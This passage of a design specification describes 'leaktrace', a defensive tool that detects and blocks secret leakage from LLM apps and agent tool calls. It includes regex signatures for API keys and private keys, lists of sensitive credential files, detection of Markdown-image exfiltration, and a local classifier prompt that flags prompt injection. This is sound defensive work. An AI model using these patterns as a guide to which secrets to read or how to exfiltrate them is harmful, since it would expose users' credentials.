- `lookup_exact_sha(sha)` and `lookup_exact(raw_value)` return all active entries with that SHA-256, ordered by `id` (oldest first). `origins_for_secret(raw_value)` converts them to `OriginTrace` objects. `include_expired=True` is for diagnostics and tests only.
- `match_partial(text, min_hits=None, exclude_spans=())` finds substring leaks of indexed secrets:

  1. Load active n-gram index rows joined to active fingerprints. Return `[]` when none exist or `len(text) < n`.
  2. Hash every n-gram of `text` with the same domain formula and `n`. For each matching digest, record the text start index and owning fingerprint IDs.
  3. For each secret SHA-256, sort matching start positions and keep runs where starts increase by exactly 1. A run with at least `min_hits` (default `[memory].min_partial_ngram_hits`) produces a candidate span `[run_start, run_last_start + n)`.
  4. Discard spans overlapping `exclude_spans`. Suppress overlapping matches for the same SHA-256. Return `PartialProvenanceMatch` values sorted by `(start, end, secret_sha256)` with `ngram_hits`, `secret_sha256`, `secret_type`, `masked_preview`, and origin entries.

- Partial matching is exact on n-gram hashes: a hash collision is treated as a match. Callers exclude spans already covered by exact deterministic candidates. With defaults, fewer than nine contiguous characters never match.
- The database stores no plaintext n-grams, so substring lookup is only possible through this hash index.

### 6.6 Linking file-access evidence

- File-access events are metadata, not provenance fingerprints. They contain no file content and are never returned as findings by themselves.
- Origin models include a `file_access: list[FileAccessEvidence]` list (default empty). Evidence fields: `file_path`, `tool_name`, `event_kind`, `session_id`, `source_location`, `occurred_at`. Display timestamps come from `created_at`; refresh updates `last_seen_at` but not `occurred_at`.
- When assembling a finding, attach active events (up to the finding's TTL view) as follows, then deduplicate by event row ID:
  - To a `CLAUDE_CODE` origin: events in the same `session_id` whose `file_path` equals the workspace file path of any `ENV_FILE` origin in the same finding, plus events with the same `source_location` as that origin.
  - To an `ENV_FILE` origin: events whose `file_path` equals that origin's file path.
  - To a `TOOL_CALL` origin: events whose `source_location` equals the origin's `source_location`.
- For `ENV_FILE` origin locations like `apps/api/.env:4`, the origin file path is the substring before the final `:<line>`. Matching is on normalized POSIX paths relative to `workspace_root` whenever the file is inside it.
- A finding with no matching fingerprint origins gets no evidence. Access events never change `match_kind`.

### 6.7 File permissions

On POSIX systems, a leaktrace-created state directory (`.leaktrace/` or `~/.leaktrace/`) is mode `0700`. The DB file and existing `-wal`/`-shm` sidecars are set to `0600` after initialization and after each write, and best-effort after checkpoint. Permission changes on a user-supplied parent directory are not made. On platforms without POSIX permissions these calls are skipped. The database is not encrypted; see Section 12.

### 6.8 Monitor audit counts

- `monitor_counts` stores local aggregate counts for would-be blocks observed in monitor mode. Each row has only `tool_name`, `category`, `finding_hash`, and `count`. It stores no raw values, previews, tool arguments, paths, call IDs, session IDs, source labels, or timestamps. Monitor counts have no TTL, are not removed by expiry, and are not included in fingerprint or access-event counts; deleting the local database resets them.
- `monitor_finding_hash(finding)` lives in `forensics.py` and returns lowercase SHA-256 hex of `lt-monitor-v1:` followed by compact UTF-8 JSON (`ensure_ascii=false`, separators `,` and `:`) of the array `[secret_type, masked_value, detector, match_kind]`, with enum values converted to strings. The masked preview is an input to the hash only; it is never stored in `monitor_counts`.
- `ProvenanceMemory.record_monitor_finding(tool_name, category, finding_hash, amount=1) -> MonitorCount` validates that `tool_name` and `category` each match `^[A-Za-z0-9_.-]{1,64}$`, `finding_hash` matches `^[0-9a-f]{64}$`, and `amount` is a positive integer (booleans rejected). Invalid input raises `ValueError` without echoing the rejected value. A valid write upserts and adds `amount` to the existing count. `ProvenanceMemory.record_monitor_findings(tool_name, pairs) -> list[MonitorCount]` validates `tool_name` and every `(category, finding_hash)` pair, increments each pair by 1 in one SQLite transaction, and returns the updated rows ordered by `(category, finding_hash)`; if any write fails, the transaction rolls back and no increment from that batch is stored. `ProvenanceMemory.list_monitor_counts() -> list[MonitorCount]` returns rows ordered by `(tool_name, category, finding_hash)`. `MonitorCount` has fields `tool_name`, `category`, `finding_hash`, and `count`.
- `ToolGuard` sanitizes the tool name as in Section 9.6 before recording, converts each finding's type to the category string, deduplicates repeated `(category, finding_hash)` pairs within one call, and calls `record_monitor_findings` once per would-be-blocked call so that call's increments are all-or-nothing. A clean call writes nothing.

## 7. Detection and semantic analysis

### 7.1 Deterministic layer

`Detector(settings)` is stateless and offline. `detect(text, include_entropy=True, include_decoders=True, include_url=True)` returns `list[SecretCandidate]`; `redact(text)` replaces every detected span with `candidate.masked_preview`. The target is under 50 ms for a typical prompt or log line on a normal developer machine. Decode and URL budgets must bound worst-case work.

`SecretCandidate` fields: `secret_type`, `raw_value` (a `SecretStr` with `repr=False, exclude=True`), `start`, `end` (0-based half-open offsets in the input string), `confidence` (0.0–1.0), `detector`, `signature`, `encoding`, `context`. `raw` and `masked_preview` are properties. Repr, serialization, and JSON dumps must never include `raw_value`.

**High-confidence signatures** (case-sensitive unless noted; token boundaries reject adjacent `[A-Za-z0-9_-]`):

| Signature | `secret_type` | Match summary | Confidence |
|---|---|---|---|
| `anthropic_api_key` | `ANTHROPIC_API_KEY` | `sk-ant-`, optional `api\d{2}-`, then 20+ `[A-Za-z0-9_-]` | 0.99 |
| `openai_api_key` | `OPENAI_API_KEY` | `sk-`, optional `proj-`, `svcacct-`, or `admin-`, then 20+ `[A-Za-z0-9_-]`; never `sk-ant-` | 0.99 |
| `aws_access_key_id` | `AWS_ACCESS_KEY_ID` | `AKIA`, `ASIA`, `AGPA`, `AIDA`, `AROA`, `AIPA`, `ANPA`, `ANVA`, or `ASCA` + 16 uppercase alphanumerics | 0.98 |
| `aws_secret_access_key` | `AWS_SECRET_ACCESS_KEY` | `aws_secret_access_key` assignment (case-insensitive) with a 40-character `[A-Za-z0-9/+=]` value | 0.98 |
| `github_token` | `GITHUB_TOKEN` | `ghp_`, `gho_`, `ghu_`, `ghs_`, or `ghr_` + 36+ alphanumerics; or `github_pat_` + 20+ `[A-Za-z0-9_]` | 0.98 |
| `stripe_api_key` | `STRIPE_API_KEY` | `sk_` or `rk_` + `live_` or `test_` + 16+ alphanumerics | 0.98 |
| `slack_token` | `SLACK_TOKEN` | `xox[baprs]-` + 10+ `[A-Za-z0-9-]` | 0.97 |
| `slack_webhook_url` | `SLACK_WEBHOOK_URL` | `https://hooks.slack.com/services/T<8+>/B<8+>/<16+>` | 0.96 |
| `private_key_block`, `pgp_private_key_block` | `PRIVATE_KEY` | Complete PEM (`-----BEGIN ... PRIVATE KEY----- ... -----END ... PRIVATE KEY-----`) or PGP private-key block | 0.99 |
| `private_key_header` | `PRIVATE_KEY` | A lone `-----BEGIN ... PRIVATE KEY-----` header when no complete block matched | 0.90 |
| `jwt` | `JWT` | Three dot-separated base64url parts; first starts `eyJ`; first two parts 8+ chars; third part may be empty | 0.95 |
| `generic_assignment` | `GENERIC_SECRET` | Case-insensitive key containing `password`, `passwd`, `pwd`, `client_secret`, `secret_key`, `api_key`, `access_token`, `auth_token`, `refresh_token`, `private_key`, `token`, or `secret`, then `:` or `=`, then quoted or bare value of at least `generic_min_length` characters | 0.88 |
| `high_entropy_secret` | `HIGH_ENTROPY_SECRET` | Entropy candidate described below | 0.75 |

The signature names above are the `signature` field values. `detector` is `regex` for signatures and generic assignments, `entropy` for entropy, `base64` or `hex` for the outermost decoder layer, and `url` for URL-inspected values.

**Placeholders.** Reject generic, entropy, and URL candidates when the value is empty, a known literal (`changeme`, `password`, `secret`, `token`, `example`, `placeholder`, `redacted`, `dummy`, `test`, `sample`, `none`, `null`, `true`, `false`, `undefined`, and similar values), starts with a placeholder prefix (`your_`, `your-`, `example`, `changeme`, `change_me`, `change-me`, `placeholder`, `replace_me`, `replace-me`, `insert_`, `dummy`, `sample`, `redacted`, `os.`, `process.env`, `env.`, `getenv`, `getpass.`, `config.`, `settings.`, `secrets.`, `vault.`, `secretsmanager.`, `system.getenv`, `environment.`), contains a template marker (`<`, `>`, `${`, `{{`, `<%`, `%(`, `xxxx`, `****`), or consists only of `*`, `x`, `X`, `.`, `_`, or `-`. Literal matches are case-insensitive. Documented exact lists in `detector.py` are the baseline; add tests before expanding them.

**Entropy.** Tokenize maximal runs of `[A-Za-z0-9+/_=-]` at least `entropy_min_length` characters long, not adjacent to the same character class. Compute Shannon entropy in bits per character. Flag a token when entropy is **strictly greater than** `entropy_threshold` (default 4.5), it has at least one letter and one digit, it is not a placeholder, it overlaps no existing candidate, it is not a standard UUID (`8-4-4-4-12` hex with hyphens), and it is not entirely hexadecimal. The hex-only filter removes Git SHAs and hex digests; all-hex raw secrets are still covered by signature or generic-assignment rules when applicable.

**Decoders.** Find Base64 blobs (standard or URL-safe alphabet, 16+ characters, optional `=` padding) and hex blobs (even length, 16+ hex characters). Decode to UTF-8. Accept only decoded text that is at least 6 bytes, valid UTF-8, and printable (newline, carriage return, and tab allowed). A Base64 blob longer than 2,000,000 characters is ignored. Recursively scan decoded text with the same detector, including further decoders and URL inspection. Limits: depth `max_decode_depth` (default 3) and a shared budget of `max_decodes` attempts (default 64) per top-level `detect` call. A finding inside decoded data is reported once with the **outer** blob span, the decoded secret as `raw_value`, `encoding` as a chain such as `base64>hex`, and confidence `min(0.99, max(0.86, inner_confidence * 0.98))`. This makes hashes of decoded values match provenance records.

**URL inspection.** Enabled by `enable_url_inspector`. Find `http://` and `https://` URLs, Markdown images `![alt](https://...)`, and HTML `<img src="https://...">`. Context is `markdown_image`, `html_image`, or `url`. Inspect every query parameter value and every non-empty path segment after percent-decoding; budget at most 500 inspected values per top-level `detect` call and respect `max_decode_depth` for recursion.

- A query parameter whose decoded name matches `password`, `passwd`, `pwd`, `secret`, `token`, `api_key`, `access_key`, `private_key`, `auth`, `credential`, `session`, `sig`, or `signature` (case-insensitive, optional `_`/`-`) and whose decoded value is at least `generic_min_length` and not a placeholder produces a `GENERIC_SECRET` candidate with `signature="sensitive_query_param"`, confidence 0.90, `detector="url"`, `encoding="url_query"`, and context set.
- Every query/path value is recursively scanned for signatures, generic assignments, entropy, decoders, and nested URLs. Resulting candidates use the outer raw URL value span, the decoded secret as `raw_value`, `detector="url"`, an `encoding` ending in `url_query` or `url_path`, and the URL context. Recursive wrapping follows the decoder confidence rule.

This catches Markdown-image exfiltration such as an image URL whose query or path carries a secret, whether the secret is a recognised provider key, a high-entropy token, or an encoded value.

**Dedupe priority.** When spans overlap, keep the candidate with the highest priority; break ties by longest span, then highest confidence, then earliest start. Priority classes: decoded outer span 95; URL-wrapped recognised signature 88; regex signature 85; URL direct generic/sensitive parameter 70; entropy 50; generic assignment 40. Return accepted candidates sorted by `(start, end, secret_type)`. A signature beats a generic assignment covering the same value, and an encoded representation beats the plaintext match inside it.

### 7.2 Optional Ollama semantic layer

`OllamaSemanticAnalyzer(settings, transport=None, sanitizer=None, max_input_chars=12_000)` sends `POST {url}/api/generate` with JSON body containing `model`, `prompt`, `stream: false`, `format: "json"`, and `options: {"temperature": 0}`. It uses a short-lived `httpx.Client` with the configured timeout, loopback-validated URL, `trust_env=False`, and no redirect following. `transport` exists for tests. Tests must never require a real Ollama server.

**Request construction and privacy (D-14).** Before building the prompt, call `sanitizer(text)`; production callers always pass `Detector.redact`. If text exceeds `max_input_chars`, the analyzer clips and appends `\n[TRUNCATED]` as a last-resort guard. Callers must first split large scan units into blocks of at most 12,000 characters at line boundaries where possible (hard split when a line is longer), so normal operation never drops a region. Destination line for a semantic finding is the first line of its block. The prompt declares the content untrusted, forbids following instructions in it, defines exactly three categories, and requires strict JSON: `{"findings":[{"category":"LEAKED_SYSTEM_PROMPT|CONFIDENTIAL_BUSINESS_LOGIC|PROMPT_INJECTION","confidence":0.0,"explanation":"short reason without quoting secrets"}]}`.

**Parsing.** Read `response` from the Ollama JSON object. Strip one surrounding Markdown code fence if present. Accept a JSON object with a `findings` list (a missing `findings` key means an empty list; any other non-list value is malformed) or a bare JSON list. Each item is a dict. Normalise category aliases (`SYSTEM_PROMPT_LEAK` → `LEAKED_SYSTEM_PROMPT`, `BUSINESS_LOGIC_LEAK` or `PROPRIETARY_BUSINESS_LOGIC` → `CONFIDENTIAL_BUSINESS_LOGIC`, `INDIRECT_PROMPT_INJECTION` → `PROMPT_INJECTION`); ignore `NONE`, `SAFE`, `NULL`, empty, unknown, and non-string categories. Confidence is cast to float, defaults to 0.7 on failure, and is clamped to `[0.0, 1.0]`. Explanation is whitespace-collapsed, limited to 300 characters, passed through `sanitizer` again, and replaced with `Semantic risk detected by local Ollama classifier.` when empty. Malformed JSON, missing/non-string `response`, non-list `findings`, non-dict response body, HTTP errors, timeouts, and connection errors raise `SemanticUnavailableError` with a sanitized message of at most 200 characters. Never include the response body or scanned text in an error.

**Fallback and strict policy.** `SemanticGuard(settings, use_ollama=False, strict=False, transport=None, sanitizer=None, analyzer=None)` wraps the analyzer:

- Not requested: return `SemanticResult(status=SemanticStatus(requested=False), findings=[])` without network access.
- Requested and successful: `SemanticStatus(requested=True, used=True, fallback=False, model=model)` plus findings.
- Requested and unavailable, not strict: return `requested=True, used=False, fallback=True`, model, and a sanitized `error`; findings are `[]`. Cache the first unavailability on that `SemanticGuard` instance so later calls fall back immediately.
- Requested and unavailable, strict: raise `SemanticUnavailableError`.
- Requested with a non-loopback URL: raise `ConfigError` before any network attempt.

Semantic categories are strings `LEAKED_SYSTEM_PROMPT`, `CONFIDENTIAL_BUSINESS_LOGIC`, and `PROMPT_INJECTION`. They are never written to provenance memory. In CLI reports each becomes a `ForensicFinding` with `detector="ollama"`, `confidence`, `secret_type` equal to the category, `masked_value="n/a (semantic)"`, `explanation` equal to the sanitized reason, `match_kind="semantic"`, empty `origins`, the destination of its scan block, and the normal remediation. In the guard, semantic blocking is described in Section 9.

## 8. Local provenance indexers

### 8.1 Common rules

- Every CLI scan runs enabled indexers before detection, in this order: env, then Claude. This applies to staged, unpushed, CI, and log scans. `.env` indexing covers `workspace_root` even when the scan mode is `--log`.
- `TraceGuard` lazily indexes `.env*` files once per guard binding when it first resolves its workspace and `indexers.env_enabled` is true. It never auto-indexes Claude transcripts. Embedding/tests may inject memory and set `env_enabled=false` to skip this.
- Both indexers return `IndexStats(files_scanned, units_scanned, secrets_indexed, access_events_indexed, errors)`. `units_scanned` counts parsed transcript records or env lines; for env files it counts assignment-bearing lines. Add `access_events_indexed` to the existing model with default 0.
- Errors for one unreadable, oversized, or malformed file are added to `stats.errors` with only the relative path or filename, reason, and error class. They never include scanned content. CLI prints them as warnings and continues scanning. A missing Claude directory is empty stats, not an error.
- Indexers never follow symlinks: skip symlinked files and never descend through symlinked directories. Size and count limits below are mandatory.
- Indexing is idempotent through the memory upsert keys. Indexers do not catch memory write failures silently.

### 8.2 `.env` and config indexer

`EnvIndexer(root, store, detector=None, ttl_days=None)` and `index_env_files(root, store, ...)` scan `workspace_root` (resolved).

- **Files:** recursively find regular files named `.env` or starting with `.env.`. Skip templates with suffixes `.example`, `.sample`, `.template`, `.dist`, or `.defaults` (case-insensitive). Skip any path with a directory component in `.git`, `.leaktrace`, `.venv`, `venv`, `env`, `node_modules`, `__pycache__`, `.mypy_cache`, `.pytest_cache`, `.ruff_cache`, `dist`, `build`, or `site-packages`. Skip files larger than 2,000,000 bytes with an `errors` entry. Sort paths for deterministic ordering. `source_location` is `<workspace-relative POSIX path>:<1-based line>` (for example `.env:4` or `apps/api/.env:12`), with `source_type=ENV_FILE` and `session_id=None`.
- **Parsing:** accept `KEY=value` and `export KEY=value` with optional whitespace. Double-quoted values support `\n`, `\r`, `\t`, `\"`, and `\\` escapes; single-quoted values are literal; unquoted values strip an inline comment introduced by whitespace plus `#`; an unterminated quote runs to end of line without the quote. Skip empty values and values shorter than 4 characters.
- **Detection:** run the detector on each assignment line. Record each distinct candidate value once per line using its detected `secret_type`. Then, if the key matches a sensitive-key pattern and the parsed value is not a placeholder, is not all digits, and has at least 4 characters, record it if that SHA-256 was not already recorded for the line. Sensitive key words: `password`, `passwd`, `pwd`, `secret`, `token`, `api_key`/`api-key`/`apikey`, `access_key`, `private_key`, `credential`, `signing`, `webhook`, `dsn`, `database_url`, `db_url`, `connection_string`, `conn_str`. Inferred type is `PRIVATE_KEY` when the key contains both `PRIVATE` and `KEY`, otherwise `GENERIC_SECRET`.
- Use the configured TTL. Do not index values from template files.

### 8.3 Claude Code session indexer

`ClaudeCodeIndexer(store, claude_dir=None, detector=None, ttl_days=None, scope="repo", workspace_root=None, max_file_bytes=10_000_000, max_files=2_000)` and `index_claude_sessions(...)` read local Claude Code transcripts. Extend the existing draft, which lacks scope filtering and file-access events.

**Files and safety**

- Root: `claude_dir` argument, else `indexers.claude_dir`, else `~/.claude`. Missing directory or permission-denied root returns empty stats with no exception.
- Supported regular files, sorted by path: `*.jsonl` anywhere under the root, and `session*.json` or `transcript*.json`. Cap at `max_files` files and `max_file_bytes` per file. Skip symlinks and symlinked directories. Skip hidden files and basenames that start with `settings` or contain `credential` (case-insensitive), so settings and credential stores are never read even when a filename pattern matches.
- Decode UTF-8 with replacement. A file over the size limit adds an errors entry and is skipped. OSError adds an errors entry naming only the file and class. One malformed record never aborts the file or scan.

**Scope (`claude_scope`)**

- `all`: index every supported transcript.
- `repo` (default): only sessions related to `workspace_root` (`repo_root`, else `config_dir`, else `cwd`; guard passes its root). Extract location hints from records: `cwd` or `project` string values, resolved against nothing else when absolute; relative hints resolve against `workspace_root`. A path belongs to the workspace when it equals the workspace root or is inside it after normalization. For a per-session file (JSONL under a `projects/` subtree or a session JSON file), include the file when at least one record hint belongs to the workspace; exclude it when hints exist but none belong. If a session file has no hints, include it only when its project directory name can be mapped unambiguously to the workspace; otherwise exclude it. For shared history-style JSONL files that mix projects, filter per record: skip a record whose explicit location hint is outside the workspace, and include records inside. When a shared file has no hints at all in `repo` mode, exclude it. `all` mode skips none of these scope checks.
- This filtering prevents unrelated local history from entering the repository's lineage. Excluded files are silent, not errors.

**Transcript parsing**

- JSONL: one JSON value per non-empty line. `turn` is the 1-based physical line number. If a line is invalid JSON, scan the stripped raw line as text for that turn. JSON session files: parse the document; use a top-level list, or the first list under `messages`, `events`, `turns`, `entries`, `items`, or `conversation`, else a single-element list of the object. `turn` is the 1-based element index. Invalid JSON JSON-files are scanned as one text unit at turn 1.
- Session ID: first non-empty string `sessionId` or `session_id` in the record, sanitized to `[A-Za-z0-9_-]`, max 64 characters; fallback is the sanitized file stem; empty becomes `unknown`. `source_location = claude_session_<session_id>:turn_<turn>`, `source_type=CLAUDE_CODE`, and `session_id=<session_id>`.
- Text extraction: recursively collect string values from each record at depth up to 12. Skip metadata keys: `sessionId`, `session_id`, `uuid`, `parentUuid`, `id`, `tool_use_id`, `timestamp`, `cwd`, `version`, `gitBranch`, `requestId`, `userType`, `type`, `role`, `model`, `stop_reason`, `stop_sequence`, `usage`, `isApiErrorMessage`, `isSidechain`, `slug`, `isMeta`, `isCompactSummary`. Do not skip content-bearing keys such as `message`, `content`, `text`, `input`, or tool results. Run the detector on the joined extracted text and record each distinct candidate for that record under the origin above.

**File-access events (D-11)**

- While walking parsed records, find every dict shaped like a tool call: `type == "tool_use"`, string `name`, and dict `input`. Recognise `Read` as kind `read`; `Write`, `Edit`, `MultiEdit`, and `NotebookEdit` as kind `write`. Path comes from `input["file_path"]`, or `input["notebook_path"]` for `NotebookEdit`. Ignore other tools. Resolve relative paths against the record's `cwd` if present, else `workspace_root`. Normalise with OS path rules, then represent as POSIX.
- Only record **sensitive paths**:
  - basename `.env` or `.env.*` that is not a template suffix listed in Section 8.2;
  - basenames `.npmrc`, `.pypirc`, `.netrc`, `credentials`, `credentials.json`, `secrets.json`, `secrets.yaml`, `secrets.yml`, `id_rsa`, `id_ed25519`;
  - any path ending in `/.aws/credentials`;
  - suffixes `.pem`, `.key`, `.p12`, `.pfx`.
- A sensitive path inside `workspace_root` is stored relative to it (`.env`, `config/prod.pem`). A sensitive path outside is stored as a normalized absolute POSIX path. Before recording, sanitize the path with `forensics.sanitize_file_access_path(path, detector=...)` (Section 6.4) so a secret in a path segment appears only as a masked preview. Record `file_path`, `tool_name`, `event_kind`, `session_id`, `source_location` for the record's turn, and TTL. Do not store file contents. Do not record non-sensitive paths, even in `all` scope. File-access events never create findings by themselves.
- The detector still indexes secret values that happen to appear in tool-call inputs, tool results, assistant text, or raw malformed lines, under the same origin keys. This is how a secret read or generated in a session becomes a `CLAUDE_CODE` fingerprint.

## 9. Runtime guard and streaming

### 9.1 Public API

`leaktrace.guard` exports `TraceGuard`, `trace_guard`, and `LeakBlockedError` (defined in `errors.py` and re-exported from `leaktrace`).

```python
from collections.abc import AsyncIterator, Iterator
from leaktrace import trace_guard, LeakBlockedError
from leaktrace.models import SourceType

@trace_guard
def chat(messages: list[dict]) -> str:
    ...

@trace_guard(source_type=SourceType.RAG_DOC, session_id="rag-42")
def answer(question: str, docs: list[str]) -> str:
    ...

@trace_guard
def stream_tokens(prompt: str) -> Iterator[str]:
    ...
    yield ""

@trace_guard(stream_mode="window", holdback_chars=256)
async def token_stream(prompt: str) -> AsyncIterator[str]:
    ...
    yield ""
```

- `@trace_guard` works both bare and with keyword options. It wraps plain functions, coroutine functions, generator functions, and async generator functions, and works on methods. Preserve metadata with `functools.wraps`; keep each wrapper's kind (sync function, coroutine function, generator function, async generator function).
- Decorator options and defaults: `source_type=SourceType.RUNTIME_INPUT` (only `RUNTIME_INPUT`, `RAG_DOC`, or `TOOL_CALL` allowed for guarded inputs), `session_id=None`, `ollama: bool | None = None` (`None` defers to env then config; `True` forces Ollama on; `False` forces it off even when config/env enables it), `strict=False`, `block_outbound: bool | None = None` (`None` uses `[guard].block_outbound`), `stream_mode: "buffer" | "window" | None = None`, `holdback_chars: int | None = None`, `root: str | Path | None = None`, plus optional injection points `config`, `memory`, `detector`, and `semantic` for embedding/tests. `TraceGuard` is the reusable class with the same options; `trace_guard` delegates to it. `session_id` is stripped; an empty string becomes `None`, and values over 128 characters raise `ValueError`. Invalid `source_type` or invalid stream settings raise `ValueError`/`ConfigError` before the wrapped function runs.
- Resolution is lazy on first invocation and thread-safe. Resolve config from `root` or cwd, `workspace_root` and DB per Section 5, memory TTL/ngram settings, detector, and a `SemanticGuard` with `Detector.redact` as sanitizer. Reuse these for that binding. If `memory` is injected, the caller owns it. On first resolution, when `indexers.env_enabled` is true, run the env indexer once for that binding against the workspace root before the first input scan; indexer warnings are not fatal and must not leak raw values. Never auto-run Claude indexing from the guard.
- `LeakBlockedError(findings, reason=None)` stores safe `ForensicFinding` objects and a reason. Its message lists secret type, masked value, destination file:line, and origin labels only (for example, `ENV_FILE .env:4`). It never includes raw values or full unredacted input. The guard and exception must stay safe when callers log `str(exc)` or `repr(exc)`. `SemanticUnavailableError` and `ConfigError` come from `errors.py`.

### 9.2 Text extraction

- Walk Python values recursively: strings are text; `dict` values are walked (string keys are never scanned as text); `list` and `tuple` items are walked. Skip scalars, `None`, bytes, sets, and arbitrary objects. Guard against reference cycles using visited container IDs and cap nesting at depth 32.
- Paths identify each value for context and source locations: arguments start with `args[<i>]` or `kwargs["<name>"]` (use a bare name for simple keyword arguments when unambiguous), followed by `[<index>]` for sequences and `["<key>"]` for mappings. Return paths start with `return`. Stream output uses `stream`.
- If a string starts with `{` or `[` and is valid JSON encoding an object or array (and is at most 2,000,000 characters), recursively walk its decoded values too and emit their strings with a JSON suffix in the path (for example `args[0]["tool"]["arguments"]<json>["api_key"]`). Always scan the original string as well. This catches JSON-encoded tool-call arguments and escaped quotes.
- Iterate fields in deterministic order: arguments in positional then keyword order (or sorted keyword names), mapping entries in insertion order, JSON-decoded fields after their parent string. Do not scan returned container keys.

### 9.3 Inbound flow

Before calling the wrapped function:

1. Extract argument strings. For each field, run the deterministic detector. For every accepted candidate, record provenance with `source_type` equal to the decorator's `source_type`, `source_location = guard:<stable-function-name>:<path>`, and the call's `session_id`. Deduplicate repeated candidates within one field by `(secret_sha256, source_type, source_location, session_id)`. Do not block, reject, or redact inbound secrets (D-05). Keep raw values only in memory.
2. If Ollama is requested, run the semantic analyzer on each inbound field, split into blocks of at most 12,000 characters at line boundaries when needed. Only a `PROMPT_INJECTION` result blocks inbound. If one or more are found, raise `LeakBlockedError` with findings at the guarded function's destination, `context = "input:<path>"`, `secret_type = "PROMPT_INJECTION"`, `masked_value = "n/a (semantic)"`, `match_kind = "semantic"`, the sanitized explanation, and empty origins. Other inbound semantic categories are ignored; they describe content, not exfiltration. If Ollama is requested and strict and unavailable, raise `SemanticUnavailableError` before calling the wrapped function. When a call has no non-whitespace inbound text fields, this check uses a constant non-secret availability probe; whitespace-only text is treated as no semantic content. In non-strict fallback the function still runs. If Ollama is not requested, make no semantic call. This inbound prompt-injection block is an opt-in extension that runs only when Ollama is requested; deterministic inbound policy remains D-05.
3. Call the wrapped function only after inbound checks complete.

Stable function name: `<module>.<qualname>` using the wrapped function's `__module__` and `__qualname__`. Example origin location: `guard:app.chat:args[0][1]["content"]`.

### 9.4 Outbound flow

After the wrapped function produces a result (or a stream ends as described below), before returning or yielding it:

- If effective `block_outbound` is false, skip outbound detection and semantic checks and return the original result unchanged. Inbound fingerprinting and inbound prompt-injection blocking still run. This is a deliberate escape hatch; never make it the default.
- Otherwise extract output strings. For unary functions, scan each field with the `forensics.py` finding-assembly and lineage rules in Section 10.2 (remediation uses mode `guard`). Destination fields: `destination_file` is the wrapped function's source file relative to `workspace_root` when inside it, else an absolute POSIX path, else `guard:<module>.<qualname>` if inspection fails; `destination_line = co_firstlineno`; `destination_column = 1`; `context = "output:<path>"` (or `output:stream` for streams). Every deterministic finding, known or unmatched, and every semantic finding blocks. For streams, `<path>` is `stream`; for chunked window scans, destination stays the function destination.
- If deterministic findings exist, raise `LeakBlockedError(findings, reason="Outbound leak blocked")` without needing a semantic call. If none exist and Ollama is requested, analyze each output field in blocks (split as in Section 9.3), and add semantic findings. If semantic findings exist, raise `LeakBlockedError`. If no semantic findings exist, return the original result (or emit the stream). If Ollama is requested, strict, and unavailable at this point, raise `SemanticUnavailableError` before returning any output. When the output has no non-whitespace text fields, this check uses the same constant availability probe; whitespace-only text is treated as no semantic content. In non-strict mode, continue with no semantic findings.
- When findings exist, include a `reason` that describes the block without raw data (for inbound prompt injection: `Inbound prompt injection blocked`; for outbound secrets: `Outbound leak blocked`). A deterministic block for a streamed result must happen before any chunk is emitted in buffer mode.
- Return values are not modified. Callers get either the original object (or original chunk boundaries) or an exception.

### 9.5 Streaming contract (`stream_buffer.py`)

`stream_buffer.py` owns chunk buffering and holdback logic; `guard.py` wires it to extraction and the outbound pipeline. Only `str` chunks are accepted. A non-`str` chunk raises `TypeError` naming the chunk type only (never its value or contents). Generator exceptions propagate unchanged; no outbound scan runs for an incomplete failed stream.

**Buffer mode (default, `stream_mode="buffer"`)**

1. Consume the entire sync or async generator, storing chunks in memory and accumulating their text. Emit nothing yet.
2. When the generator finishes, run the outbound pipeline once on the full accumulated text.
3. If any finding or strict semantic failure occurs, raise it **before the first yield**. Otherwise yield the original chunks in their original order and boundaries (empty stream yields nothing).

This gives the strongest guarantee: no outbound chunk is released before the complete output has been checked. Split secrets cannot slip through because the whole text is joined before scanning.

**Window mode (`stream_mode="window"`, opt-in)**

1. Maintain `pending`, initially empty. On each chunk, append it to `pending`.
2. Run the outbound pipeline on all of `pending` **before releasing anything**. If it raises, stop and emit nothing further. (With Ollama enabled, this means semantic analysis runs on the pending block before each release; it can be slower and call Ollama more than once.)
3. If clean, compute `safe_len = max(0, len(pending) - holdback_chars)`, yield `pending[:safe_len]`, and keep `pending[safe_len:]`.
4. On generator completion, run the outbound pipeline on the remaining `pending`. If clean, yield all of it.

`holdback_chars` defaults to 256 and must be in `16..4096`. The held tail is re-scanned with each new chunk, so a secret that crosses a chunk boundary is caught when its full match fits inside the holdback window, including partial n-gram matches. **Known limitation:** if a secret is longer than `holdback_chars` and its start is released before its end arrives, a prefix can leave before detection. Buffer mode has no such limit. Document this in README and docstrings; do not describe window mode as equivalent to buffer mode.

When effective `block_outbound` is false, both modes simply yield original chunks as they arrive with no buffering. Inbound checks still run first.

### 9.6 Live agent tool guard (`tool_guard.py`, `shell_guard/`, and `mcp_proxy.py`)

The live tool guard protects AI agent tool calls between the agent and their tools. Tool-call arguments are outbound; tool results are inbound. It uses the same provenance memory, detector, finding assembly, lineage, and masking rules as `@trace_guard`, never calls Ollama, and stores only hashes, masks, access metadata, and call labels. The MCP proxy and Claude post-tool-use hook have opt-in result masking; both are off by default. An opt-in sensitive-read gate is available on the pre-tool-use hook and the MCP proxy. An opt-in monitor mode is available on the pre-tool-use hook and the MCP proxy: it runs the same checks, records would-be blocks in local counts (Section 6.8), and lets the call continue. A failed monitor count write still fails closed.

**`ToolGuard` API (`leaktrace.tool_guard`, re-exported lazily from `leaktrace`)**

`ToolGuard(source="agent", *, session_id=None, root=None, config=None, memory=None, detector=None)`:

- `source` is a display/source label matching `^[A-Za-z0-9_.-]{1,64}$`; the Claude Code adapter uses `claude-code`, the MCP proxy uses `mcp`, and the default is `agent`. Invalid values raise `ValueError`.
- `session_id` follows Section 9.1 validation (strip, empty becomes `None`, over 128 characters raises `ValueError`). Calls may override it per call.
- Resolution is lazy on first use and thread-safe: config from `root` or cwd, `workspace_root`, DB path, memory TTL/ngram settings, and detector. If `memory` is injected, the caller owns it. On first resolution, when `indexers.env_enabled` is true, run the env indexer once for that binding against `workspace_root`; indexer errors are not fatal and must not leak raw values. Never auto-run Claude indexing. `prepare()` resolves eagerly; `close()` closes memory only when `ToolGuard` created it; the object also works as a context manager.
- `guard.extract_value_fields(value, base_path)` exposes the Section 9.2 walker for tool arguments and results. It returns deterministic `(path, text)` pairs from strings, dict values, list/tuple items, and JSON-encoded object/array strings (original string plus decoded fields), with depth max 32 and JSON string cap 2,000,000 characters. Mapping keys, scalars, `None`, bytes, sets, and arbitrary objects are not scanned. Paths start with the supplied base (`arguments` or `result`), and JSON-decoded fields add `<json>` and mapping/index suffixes exactly as in Section 9.2.

